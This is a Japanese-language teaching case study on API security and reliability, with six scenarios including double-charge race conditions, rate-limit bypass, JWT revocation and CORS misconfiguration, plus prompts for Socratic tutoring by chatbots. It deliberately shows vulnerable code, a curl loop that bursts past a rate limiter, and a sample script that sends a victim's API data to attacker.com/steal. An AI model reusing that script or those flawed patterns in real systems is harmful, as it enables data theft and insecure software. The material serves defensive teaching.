# API Security & Reliability - ケーススタディ

## このケーススタディの使い方

### モバイルでの学習を想定

- 各シナリオは「折りたたみ」で詳細を表示
- コードブロックは最小限に
- 図は縦方向（Mermaid TD）

### AI Mentorとの対話学習

各シナリオの末尾に「AI Socraticプロンプト」があります。ChatGPT/Claude等のAIに貼り付けて、段階的に理解を深めてください。

---

## シナリオ1: Race Conditionによる2重課金

### 状況

決済APIで、ネットワーク不安定時に2重課金が発生しています。

<details>
<summary><strong>📱 API仕様を表示（タップ）</strong></summary>

```python
@app.post("/api/payment")
def create_payment(user_id: int, amount: int, idempotency_key: str):
    # 既に処理済みか確認
    existing = redis.get(f"idempotency:{idempotency_key}")
    if existing:
        return {"status": "already_processed", "transaction_id": existing}

    # 残高確認
    user = db.query("SELECT balance FROM users WHERE id = ?", user_id)
    if user.balance < amount:
        return {"error": "Insufficient balance"}

    # 決済処理
    transaction_id = process_payment(user_id, amount)

    # 残高減算
    db.execute("UPDATE users SET balance = balance - ? WHERE id = ?", amount, user_id)

    # Idempotency Keyを保存
    redis.set(f"idempotency:{idempotency_key}", transaction_id, ex=86400)

    return {"transaction_id": transaction_id}
```

</details>

### 問題の発生タイムライン

```
時刻       | Request A                          | Request B
-----------|------------------------------------|---------------------------------
10:00:00.0 | GET idempotency:key123 → null     |
10:00:00.1 |                                    | GET idempotency:key123 → null
10:00:00.2 | 決済処理（$100）                    |
10:00:00.3 |                                    | 決済処理（$100）← 2重課金！
10:00:00.4 | SET idempotency:key123            |
10:00:00.5 |                                    | SET idempotency:key123
```

---

### 設問1: Race Conditionのメカニズム

**なぜ2重課金が発生するのか、GETとSETの間のタイミング問題を説明してください。**

<details>
<summary><strong>💡 ヒント</strong></summary>

- GETとSETは別々のコマンド（アトミックでない）
- 0.1秒の間に何が起こるか？

</details>

---

### 設問2: SETNX実装

**このRace Conditionを防ぐために、Redisの`SETNX`（SET if Not eXists）を使った実装を書いてください。**

**要件**:
1. ロック取得（`nx=True`）でアトミック操作
2. デッドロック防止（`ex=30`で自動解放）
3. ロック取得失敗時のリトライ戦略

<details>
<summary><strong>💡 ヒント: SETNXの基本構文</strong></summary>

```python
lock_acquired = redis.set(
    f"lock:idempotency:{key}",
    "processing",
    nx=True,  # Not Exist: 存在しない場合のみセット
    ex=30     # 30秒後に自動削除
)
```

</details>

---

### 設問3: 対策のトレードオフ評価

**以下の対策をそれぞれ評価してください（メリット・デメリット）:**

#### 対策A: Redisロック（SETNX）

<details>
<summary><strong>評価を記述（タップ）</strong></summary>

- **メリット**:
- **デメリット**:
- **実装コスト**:
- **推奨度**:

</details>

#### 対策B: データベーストランザクション（`SELECT ... FOR UPDATE`）

<details>
<summary><strong>評価を記述（タップ）</strong></summary>

```sql
BEGIN;
SELECT balance FROM users WHERE id = 123 FOR UPDATE;
-- ここで他のトランザクションはブロックされる
UPDATE users SET balance = balance - 100 WHERE id = 123;
COMMIT;
```

- **メリット**:
- **デメリット**:
- **実装コスト**:
- **推奨度**:

</details>

#### 対策C: 楽観的ロック（Version番号）

<details>
<summary><strong>評価を記述（タップ）</strong></summary>

```sql
UPDATE users SET balance = balance - 100, version = version + 1
WHERE id = 123 AND version = 5;
-- 更新された行数が0なら、他のトランザクションが先に更新済み
```

- **メリット**:
- **デメリット**:
- **実装コスト**:
- **推奨度**:

</details>

#### 対策D: 分散ロック（Redlock）

<details>
<summary><strong>評価を記述（タップ）</strong></summary>

- **メリット**:
- **デメリット**:
- **実装コスト**:
- **推奨度**:

</details>

---

### トレードオフ比較表（モバイル最適化）

| 対策 | 保証レベル | スループット | 実装コスト | 推奨度 |
|------|----------|------------|----------|--------|
| **SETNX** | 完全 | 中 | 中 | ★★★★★ |
| **DB FOR UPDATE** | 完全 | 低 | 低 | ★★★☆☆ |
| **楽観的ロック** | 部分的 | 高 | 中 | ★★★★☆ |
| **Redlock** | 完全 | 低 | 高 | ★★☆☆☆ |

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
決済APIで2重課金が発生。以下のコードにRace Conditionがあります。

【コード】
@app.post("/api/payment")
def create_payment(idempotency_key: str, amount: int):
    existing = redis.get(f"idempotency:{idempotency_key}")
    if existing:
        return {"status": "already_processed"}

    transaction_id = process_payment(amount)
    redis.set(f"idempotency:{idempotency_key}", transaction_id)
    return {"transaction_id": transaction_id}

【段階的な質問】
1. 「このコードで、2つのリクエストが同時に来たら何が起こりますか？」
   → 私の回答を待つ
   → 間違っていたらヒント: 「GETとSETの間に注目してください」

2. 「GETとSETの間に別のリクエストが来ると、どうなりますか？」
   → 私の回答を待つ
   → 正解なら次へ、間違っていたら図解で説明

3. 「では、どう修正すればRace Conditionを防げますか？」
   → 私の回答を待つ
   → SETNXを提案したら「なぜSETNXはアトミックなのですか？」と深掘り

4. 「SETNXの `nx=True` と `ex=30` は、それぞれ何のためですか？」
   → 私の回答を待つ
   → 正解なら「デッドロック対策についてもう少し詳しく説明してください」

5. 「決済処理が35秒かかる場合、ex=30 では問題がありますか？」
   → 私の回答を待つ
   → 正解なら対策を説明、間違っていたらヒント

【評価基準】
- アトミック操作の理解
- デッドロック対策の理解
- トレードオフの考慮

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## シナリオ2: Rate Limiting突破による DoS攻撃

### 状況

Rate Limitingを実装したにも関わらず、大量リクエストでAPIがダウンしました。

<details>
<summary><strong>📱 実装コードを表示（Fixed Window）</strong></summary>

```python
@app.before_request
def rate_limit():
    user_id = request.headers.get("User-ID")
    key = f"rate_limit:{user_id}:{int(time.time() / 60)}"

    count = redis.incr(key)
    redis.expire(key, 60)

    if count > 100:
        abort(429, "Too Many Requests")
```

</details>

### 攻撃パターン

```bash
# 攻撃者が9:00:59から大量リクエスト
for i in {1..100}; do
    curl -H "User-ID: attacker" http://api.example.com/data &
done

# 9:01:00（カウンターリセット）から再度100リクエスト
sleep 1
for i in {1..100}; do
    curl -H "User-ID: attacker" http://api.example.com/data &
done

# → 2秒間で200リクエスト成功
```

---

### 設問1: Fixed Windowの問題

**なぜFixed Windowでは攻撃を防げないのか、ウィンドウ境界の問題を図示して説明してください。**

<details>
<summary><strong>💡 ヒント: タイムライン図</strong></summary>

```
9:00:00 ---|--- 9:00:59 | 9:01:00 ---|--- 9:01:59
           100 requests | 100 requests
           ✅ Allowed   | ✅ Allowed（カウンターリセット）
```

</details>

---

### 設問2: Sliding Window実装

**Sliding Windowに変更して、この問題を解決してください。**

**要件**:
1. Redisの`ZSET`（Sorted Set）を使用
2. 過去60秒のリクエストをカウント
3. Lua scriptでアトミック実行

<details>
<summary><strong>💡 ヒント: ZSETの基本操作</strong></summary>

```python
# 古いエントリを削除
redis.zremrangebyscore(key, 0, now - 60)

# 過去60秒のカウント
count = redis.zcard(key)

# 新しいエントリ追加
redis.zadd(key, {str(now): now})
```

</details>

---

### 設問3: 追加対策の評価

**以下の追加対策をそれぞれ評価してください:**

#### 対策A: グローバルレート制限（全ユーザー合計で1000 req/min）

<details>
<summary><strong>評価を記述</strong></summary>

- **メリット**:
- **デメリット**:
- **実装**:

</details>

#### 対策B: IP制限（同一IPから100 req/min）

<details>
<summary><strong>評価を記述</strong></summary>

- **メリット**:
- **デメリット**:
- **実装**:

</details>

#### 対策C: CAPTCHA導入（レート超過時）

<details>
<summary><strong>評価を記述</strong></summary>

- **メリット**:
- **デメリット**:
- **実装**:

</details>

#### 対策D: Exponential Backoff（リトライ間隔を指数的に増やす）

<details>
<summary><strong>評価を記述</strong></summary>

- **メリット**:
- **デメリット**:
- **実装**:

</details>

---

### 設問4: アルゴリズム選定

**本番環境で、以下のどのアルゴリズムを選ぶべきですか？理由も含めて答えてください。**

**状況**:
- SPA（Single Page Application）
- 初回ロード時に5つのAPIを同時呼び出し
- 通常時は1分間に10リクエスト程度
- 悪意のあるボットを防ぎたい

**選択肢**:
1. Fixed Window
2. Sliding Window
3. Token Bucket
4. Leaky Bucket

<details>
<summary><strong>💡 判断基準</strong></summary>

- バースト対応が必要か？
- 実装の複雑さは許容できるか？
- メモリ使用量は問題ないか？

</details>

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
Fixed Window Rate Limitingを実装したが、ウィンドウ境界で攻撃を受けています。

【段階的な質問】
1. 「Fixed Windowのカウンターは、いつリセットされますか？」
   → 私の回答を待つ

2. 「9:00:59に100リクエスト、9:01:00に100リクエスト来たら、合計何秒間で何リクエストですか？」
   → 私の回答を待つ
   → 正解なら「これは問題ですか？なぜですか？」

3. 「Sliding Windowでは、どうこの問題を解決しますか？」
   → 私の回答を待つ
   → 「ウィンドウが滑る」とはどういう意味か説明を求める

4. 「ZSETを使うのはなぜですか？Stringではダメですか？」
   → 私の回答を待つ
   → 正解なら「ZSETのメモリ使用量は問題になりますか？」

5. 「SPA初回ロード時に5つのAPIを同時呼び出しする場合、どのアルゴリズムを選びますか？」
   → 私の回答を待つ
   → Token Bucketを選んだら「capacityとrefill_rateはどう設定しますか？」

【評価基準】
- ウィンドウ境界問題の理解
- アルゴリズムの特性理解
- トレードオフの考慮

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## シナリオ3: JWTの無効化ができない

### 状況

社員がログアウトした後も、盗まれたJWTトークンでAPIアクセスできてしまう問題が発生しています。

<details>
<summary><strong>📱 JWT生成コードを表示</strong></summary>

```python
@app.post("/api/login")
def login(username: str, password: str):
    user = authenticate(username, password)
    if not user:
        return {"error": "Invalid credentials"}

    # JWT生成（有効期限: 7日）
    token = jwt.encode({
        "user_id": user.id,
        "email": user.email,
        "exp": time.time() + 7*86400
    }, SECRET_KEY, algorithm="HS256")

    return {"token": token}
```

</details>

<details>
<summary><strong>📱 ログアウト実装を表示</strong></summary>

```python
@app.post("/api/logout")
def logout():
    # 何もしない（JWTはステートレスなので無効化できない）
    return {"message": "Logged out"}
```

</details>

### 問題

- 社員が退職後も7日間トークンが有効
- トークンが漏洩しても無効化できない

---

### 設問1: JWTのステートレス性

**なぜJWTは無効化できないのか、ステートレスの特性を説明してください。**

<details>
<summary><strong>💡 ヒント</strong></summary>

- JWTの検証に必要なものは？
- サーバーはどこに状態を保存していますか？

</details>

---

### 設問2: 対策の評価

**以下の対策をそれぞれ評価してください（実装コスト、スケーラビリティ、セキュリティ）:**

#### 対策A: Blacklist（無効化されたトークンをRedisに保存）

#### 対策B: Access Token（短期15分）+ Refresh Token（長期7日）

#### 対策C: JTI（JWT ID）でトークンを一意に識別

#### 対策D: Sessionに戻す

---

### 設問3: Access Token + Refresh Token 実装

**Access Token（15分）+ Refresh Token（7日）を実装してください。以下を含めること:**

1. Access Token生成（JWT）
2. Refresh Token生成（Redis保存）
3. Refresh Token使用時のローテーション（古いトークンを無効化）
4. 再利用検知（Refresh Tokenが2回使われたら全トークン無効化）

<details>
<summary><strong>💡 ヒント: Family ID</strong></summary>

```python
refresh_token_data = {
    "user_id": user.id,
    "family_id": str(uuid.uuid4()),  # 再利用検知用
    "created_at": time.time()
}
redis.set(f"refresh:{refresh_token}", json.dumps(refresh_token_data), ex=7*86400)
```

</details>

---

### 設問4: マイクロサービス環境での認証方式選定

**マイクロサービス環境（5サービス）で、月間1億リクエストの場合、どの認証方式を選ぶべきですか？**

**条件**:
1. ログアウト機能必須
2. トークン漏洩時に即座に無効化したい
3. スケーラビリティ重視

**選択肢**:
1. Session（Redis）
2. JWT（短期15分）
3. JWT + Refresh Token + Rotation

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
JWT認証を実装したが、ログアウト後もトークンが有効で無効化できません。

【段階的な質問】
1. 「JWTの検証には、何が必要ですか？」
   → 私の回答を待つ
   → 「署名検証」と答えたら「サーバーはどこに状態を保存していますか？」

2. 「なぜJWTは無効化できないのですか？」
   → 私の回答を待つ
   → 正解なら「ステートレスのメリットは何ですか？」

3. 「では、どうやってJWTを無効化しますか？」
   → 私の回答を待つ
   → Blacklistを提案したら「Blacklistを使うとステートレスのメリットが失われますか？」

4. 「Access Token（15分）+ Refresh Token（7日）では、どう解決しますか？」
   → 私の回答を待つ
   → 正解なら「Access Tokenが盗まれた場合、被害は最小限ですか？なぜですか？」

5. 「Refresh Token Rotationとは何ですか？なぜ必要ですか？」
   → 私の回答を待つ
   → 正解なら「再利用検知の仕組みを説明してください」

6. 「マイクロサービス環境（月間1億リクエスト）で、Session vs JWT + Refresh Token、どちらを選びますか？」
   → 私の回答を待つ
   → トレードオフを説明させる

【評価基準】
- ステートレス性の理解
- Access Token + Refresh Tokenのパターン理解
- トレードオフの考慮

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## シナリオ4: APIバージョニングの失敗

### 状況

APIの破壊的変更により、既存のモバイルアプリが動作しなくなりました。

<details>
<summary><strong>📱 変更前（v1）</strong></summary>

```json
GET /api/user/123

{
  "id": 123,
  "name": "Alice Smith"
}
```

</details>

<details>
<summary><strong>📱 変更後（v1を上書き）</strong></summary>

```json
GET /api/user/123

{
  "id": 123,
  "first_name": "Alice",
  "last_name": "Smith"
}
```

</details>

### 影響

- 旧バージョンのアプリが `name` フィールドを参照 → エラー
- 数万ユーザーがアプリを使えない
- AppStore審査中の新バージョンは1週間後にリリース予定

---

### 設問1: 破壊的変更の判定

**以下のそれぞれが破壊的か非破壊的か判定し、理由を説明してください:**

1. 新しいフィールドを追加（`age`フィールド追加）
2. 既存フィールドを削除（`name`削除）
3. フィールド名を変更（`name` → `first_name`）
4. デフォルト値を変更（`status`のデフォルトを "active" → "pending"）
5. 配列を返すAPIを、ページネーション付きオブジェクトに変更
6. 必須フィールドを追加（POSTリクエストに`phone`が必須に）

---

### 設問2: バージョニング戦略

**適切なAPIバージョニング戦略を提案してください。以下の項目を含めてください:**

1. バージョニング方式（URL Path / Query Param / Header）の選定理由
2. サポート期間（v1をいつまで維持するか）
3. 移行戦略（クライアントにどう通知するか）
4. 廃止予定（Deprecation）の告知方法

---

### 設問3: 緊急対応

**緊急対応として、今すぐできることを3つ提案してください。**

<details>
<summary><strong>💡 ヒント</strong></summary>

- ロールバック
- 互換性レイヤー
- クライアント側の対応

</details>

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
APIを破壊的変更し、既存のモバイルアプリが動作しなくなりました。

【段階的な質問】
1. 「`name`フィールドを`first_name`と`last_name`に分割する変更は、破壊的ですか？なぜですか？」
   → 私の回答を待つ

2. 「では、`age`フィールドを追加するだけなら、破壊的ですか？」
   → 私の回答を待つ
   → 正解なら「クライアントが新しいフィールドを無視できるのはなぜですか？」

3. 「破壊的変更を行う場合、どうすればよかったですか？」
   → 私の回答を待つ
   → バージョニングを提案したら「URL Path、Query Param、Headerのどれを選びますか？理由は？」

4. 「v1とv2を同時に維持する場合、いつまでv1をサポートしますか？」
   → 私の回答を待つ
   → 「クライアントの移行期間をどう決めますか？」

5. 「廃止予定（Deprecation）をクライアントにどう通知しますか？」
   → 私の回答を待つ
   → `X-API-Sunset`ヘッダーを提案したら「具体的な値を設定してください」

6. 「緊急対応として、今すぐできることは何ですか？」
   → 私の回答を待つ
   → ロールバック、互換性レイヤーを評価

【評価基準】
- 破壊的変更の定義理解
- バージョニング戦略の理解
- クライアントへの影響の考慮

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## シナリオ5: Refresh Tokenの漏洩

### 状況

Refresh Tokenが漏洩し、攻撃者が無限にAccess Tokenを発行できる状態になっています。

<details>
<summary><strong>📱 実装コードを表示</strong></summary>

```python
@app.post("/api/refresh")
def refresh_token(refresh_token: str):
    # Refresh Token検証（Redisから取得）
    user_id = redis.get(f"refresh:{refresh_token}")
    if not user_id:
        return {"error": "Invalid refresh token"}

    # 新しいAccess Token発行
    access_token = jwt.encode({
        "user_id": user_id,
        "exp": time.time() + 900
    }, SECRET_KEY)

    return {"access_token": access_token}
```

</details>

### 問題

- Refresh Tokenに有効期限がない（実際はRedisの`ex`で7日）
- 同じRefresh Tokenを何度でも使い回せる
- 再利用を検知できない

---

### 設問1: セキュリティ問題の指摘

**この実装のセキュリティ問題を5つ指摘してください。**

---

### 設問2: Refresh Token Rotation実装

**Refresh Token Rotation（リフレッシュトークンローテーション）を実装してください。以下を含めること:**

1. Refresh Token使用時に新しいRefresh Tokenを発行
2. 古いRefresh Tokenを無効化
3. 再利用を検知したら全トークンを無効化（Token Family無効化）

---

### 設問3: Device Binding

**Device Binding（デバイス紐付け）を実装する場合、どのような情報を使いますか？セキュリティとプライバシーのトレードオフを考慮してください。**

**候補**:
- User-Agent
- IPアドレス
- デバイスID
- 指紋認証

---

### 設問4: 攻撃シナリオへの対策

**以下の攻撃シナリオそれぞれに対する対策を提案してください:**

#### シナリオA: Refresh Tokenが盗まれ、攻撃者が別のデバイスから使用

#### シナリオB: 正規ユーザーと攻撃者が同時にRefresh Tokenを使用

#### シナリオC: XSS攻撃でRefresh Tokenが盗まれる

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
Refresh Tokenが漏洩し、攻撃者が無限にAccess Tokenを発行できます。

【段階的な質問】
1. 「この実装のセキュリティ問題を5つ挙げてください」
   → 私の回答を待つ
   → 不足があればヒント: 「Refresh Tokenの再利用に注目してください」

2. 「Refresh Token Rotationとは何ですか？」
   → 私の回答を待つ
   → 正解なら「なぜRotationが必要ですか？」

3. 「再利用検知（Reuse Detection）の仕組みを説明してください」
   → 私の回答を待つ
   → Family IDを説明したら「攻撃者と正規ユーザーが同時に使った場合、どう検知しますか？」

4. 「Device Bindingで、どの情報を使いますか？」
   → 私の回答を待つ
   → User-Agentを提案したら「User-Agentは偽造できますか？」
   → IPアドレスを提案したら「モバイル回線でIPが変わる場合は？」

5. 「XSS攻撃でRefresh Tokenが盗まれるのを防ぐには？」
   → 私の回答を待つ
   → HttpOnly Cookieを提案したら「なぜHttpOnlyが有効ですか？」

【評価基準】
- Rotationの理解
- 再利用検知の理解
- セキュリティとプライバシーのトレードオフ

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## シナリオ6: CORS設定ミスによるXSS攻撃

### 状況

悪意のあるサイトから、ユーザーのAPIにリクエストを送信される攻撃が発生しています。

<details>
<summary><strong>📱 CORS設定を表示</strong></summary>

```python
@app.after_request
def add_cors_headers(response):
    response.headers["Access-Control-Allow-Origin"] = "*"
    response.headers["Access-Control-Allow-Credentials"] = "true"
    return response
```

</details>

<details>
<summary><strong>📱 攻撃シナリオを表示</strong></summary>

```html
<!-- 攻撃者のサイト: evil.com -->
<script>
fetch('https://api.example.com/api/user/me', {
  credentials: 'include'  // Cookieを送信
}).then(r => r.json()).then(data => {
  // ユーザー情報を攻撃者のサーバーに送信
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify(data)
  });
});
</script>
```

</details>

### 被害

- ユーザーがevil.comを訪問
- 攻撃者がユーザーのセッションCookieを使ってAPI呼び出し
- ユーザー情報が盗まれる

---

### 設問1: CORSの仕組み

**なぜこの攻撃が成功するのか、CORSの仕組みとブラウザのSame-Origin Policyを説明してください。**

---

### 設問2: CORS設定の問題

**`Access-Control-Allow-Origin: *` と `Access-Control-Allow-Credentials: true` を同時に設定してはいけない理由を、仕様（RFC）の観点から説明してください。**

<details>
<summary><strong>💡 ヒント</strong></summary>

- ブラウザはこの組み合わせを拒否する
- ワイルドカード（`*`）とCredentialsの関係

</details>

---

### 設問3: 正しいCORS設定

**正しいCORS設定を実装してください。以下を考慮してください:**

1. 許可するOriginをホワイトリスト化
2. Credentialsの扱い
3. Preflight Request（OPTIONS）への対応
4. 動的Origin検証

---

### 設問4: シナリオ別CORS設定

**以下のシナリオで、CORSをどう設定すべきか答えてください:**

#### シナリオA: SPA（https://app.example.com）からAPI（https://api.example.com）を呼び出す

#### シナリオB: 複数のサブドメイン（*.example.com）を許可したい

#### シナリオC: モバイルアプリ（ネイティブ）からAPIを呼び出す

---

### AI Socraticプロンプト

```
あなたはシニアバックエンドエンジニアです。以下のシナリオについて、Socratic Methodで私の理解を確認してください。

【シナリオ】
CORS設定ミスにより、悪意のあるサイトからAPIにアクセスされています。

【段階的な質問】
1. 「Same-Origin Policyとは何ですか？」
   → 私の回答を待つ

2. 「CORSは、なぜ必要ですか？」
   → 私の回答を待つ
   → 正解なら「ブラウザがCORSをチェックするタイミングはいつですか？」

3. 「`Access-Control-Allow-Origin: *`と`Access-Control-Allow-Credentials: true`を同時に設定するとどうなりますか？」
   → 私の回答を待つ
   → 「ブラウザがこの組み合わせを拒否するのはなぜですか？」

4. 「Preflight Request（OPTIONS）とは何ですか？いつ発生しますか？」
   → 私の回答を待つ

5. 「複数のサブドメイン（*.example.com）を許可したい場合、どう設定しますか？」
   → 私の回答を待つ
   → ワイルドカードを提案したら「CORSはワイルドカード（*.example.com）をサポートしていますか？」
   → 動的検証を提案したら「具体的なコードを書いてください」

6. 「モバイルアプリ（ネイティブ）からAPIを呼び出す場合、CORSは必要ですか？」
   → 私の回答を待つ

【評価基準】
- CORSの仕組み理解
- Same-Origin Policyの理解
- セキュリティリスクの考慮

私が回答するたびに、理解度を確認し、次の質問に進んでください。
```

---

## 解答のヒント

各シナリオの解答では、以下の観点を含めて記述してください。

### 1. 根本原因
- Race Condition、ウィンドウ境界、ステートレス性、破壊的変更

### 2. トレードオフ
- 各解決策のメリット・デメリット、実装コスト

### 3. セキュリティリスク
- 攻撃シナリオと対策

### 4. 実務での判断基準
- どの状況でどの手法を選ぶか、定量的な指標

---

## 推奨回答形式

```markdown
## シナリオ1の解答例

### 1. Race Conditionのメカニズム
- 原因: GETとSETが別々のコマンドで、アトミックでない
- 発生タイミング: 0.1秒の間に別のリクエストが来ると両方とも処理される
- 図解: [タイムライン図]

### 2. SETNX実装
[コード]
- ポイント: `nx=True`でアトミック操作、`ex=30`でデッドロック防止

### 3. 各対策の評価
| 対策 | メリット | デメリット | 実装コスト | 推奨度 |
|------|---------|-----------|----------|--------|
| SETNX | 完全な保証 | ロック待ち | 中 | ★★★★★ |
| ... | ... | ... | ... | ... |

### 実務での判断基準
- 決済APIなど金額が関わる場合: SETNX必須
- 在庫管理の場合: 楽観的ロックも検討
```

---

**セキュリティは「実装して終わり」ではなく、継続的な改善とレビューが必要です。**

**AI Mentorを活用して、Socratic Methodで理解を深めてください。間違えることを恐れず、失敗から学びましょう。**
